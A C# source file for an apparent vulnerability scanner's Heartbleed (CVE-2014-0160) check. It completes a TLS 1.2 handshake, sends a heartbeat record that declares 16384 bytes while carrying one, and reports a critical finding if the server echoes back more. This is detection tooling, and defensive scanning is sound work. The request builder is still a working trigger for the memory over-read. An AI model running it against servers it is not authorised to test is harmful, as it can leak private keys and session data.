using System;
using System.Collections.Generic;

namespace probe.Core.Offensive
{
    /// <summary>Result of a Heartbleed (CVE-2014-0160) probe.</summary>
    public sealed class HeartbeatBoundsResult
    {
        /// <summary>True when the TLS 1.2 handshake completed and its Finished was verified.</summary>
        public bool HandshakeCompleted { get; set; }
        /// <summary>True when the server sent a heartbeat response.</summary>
        public bool ServerResponded { get; set; }
        /// <summary>Size of the heartbeat response payload (echoed bytes).</summary>
        public int ResponsePayloadLength { get; set; }
        /// <summary>True when the server echoed more than the single payload byte sent (an over-read).</summary>
        public bool Vulnerable { get; set; }
        public List<VulnerabilityFinding> Findings { get; set; } = new();
        public string ErrorMessage { get; set; } = string.Empty;
    }

    /// <summary>
    /// Detects the Heartbleed over-read (CVE-2014-0160) via RFC 6520 heartbeat messages. After a
    /// TLS 1.2 handshake, it sends a heartbeat request whose declared payload_length exceeds the
    /// actual payload; a vulnerable server echoes back the oversized length (leaking memory).
    /// </summary>
    public static class HeartbeatBoundsChecker
    {
        private const ushort DeclaredPayloadLength = 0x4000; // 16384: far larger than the 1 real payload byte

        public static HeartbeatBoundsResult Check(string host, int port, int timeoutMs = 15000)
        {
            var result = new HeartbeatBoundsResult();
            try
            {
                using Tls12Session session = Tls12Engine.EstablishSession(host, port, TlsProfilePresets.GetLegacy(host), timeoutMs);
                result.HandshakeCompleted = session.Result.Success && session.Result.FinishedVerified;
                if (!result.HandshakeCompleted)
                {
                    result.ErrorMessage = session.Result.ErrorMessage;
                    return result;
                }

                // Send the heartbeat request (record type 24) with a mismatched payload length.
                session.SendRaw(BuildHeartbeatRequest());

                // Read the response with a short timeout (a patched server may simply drop it).
                session.SetReadTimeout(3000);
                TlsRawRecord? response;
                try
                {
                    response = session.ReadRawRecord();
                }
                catch (System.IO.IOException)
                {
                    return result; // no response
                }

                if (response is null || response.Type != 0x18)
                {
                    return result; // no heartbeat response
                }

                result.ServerResponded = true;
                // The response echoes type(1) + payload_length(2) + payload + padding. A correct
                // echo is 1 byte of payload; Heartbleed over-reads up to payload_length bytes.
                result.ResponsePayloadLength = response.Payload.Length;
                result.Vulnerable = response.Payload.Length > 3 + 1 + 16; // > minimal 1-byte echo

                if (result.Vulnerable)
                {
                    result.Findings.Add(new VulnerabilityFinding
                    {
                        Cve = "CVE-2014-0160",
                        Name = "Heartbleed",
                        Severity = "Critical",
                        Description = "Server over-read its heartbeat buffer and echoed memory beyond the 1-byte payload sent.",
                        Evidence = $"Heartbeat response was {result.ResponsePayloadLength} bytes (expected <= 20 for a 1-byte echo)."
                    });
                }
            }
            catch (Exception ex)
            {
                result.ErrorMessage = ex.Message;
            }

            return result;
        }

        private static byte[] BuildHeartbeatRequest()
        {
            // HeartbeatMessage: type(1) + payload_length(2) + payload(1 byte) + padding(16 bytes).
            byte[] message = new byte[1 + 2 + 1 + 16];
            message[0] = 0x01; // heartbeat_request
            message[1] = (byte)(DeclaredPayloadLength >> 8);
            message[2] = (byte)(DeclaredPayloadLength & 0xFF);
            message[3] = 0x41; // 1 byte payload ('A')

            byte[] record = new byte[5 + message.Length];
            record[0] = 0x18; // heartbeat
            record[1] = 0x03;
            record[2] = 0x03;
            record[3] = (byte)(message.Length >> 8);
            record[4] = (byte)message.Length;
            message.CopyTo(record, 5);
            return record;
        }
    }
}
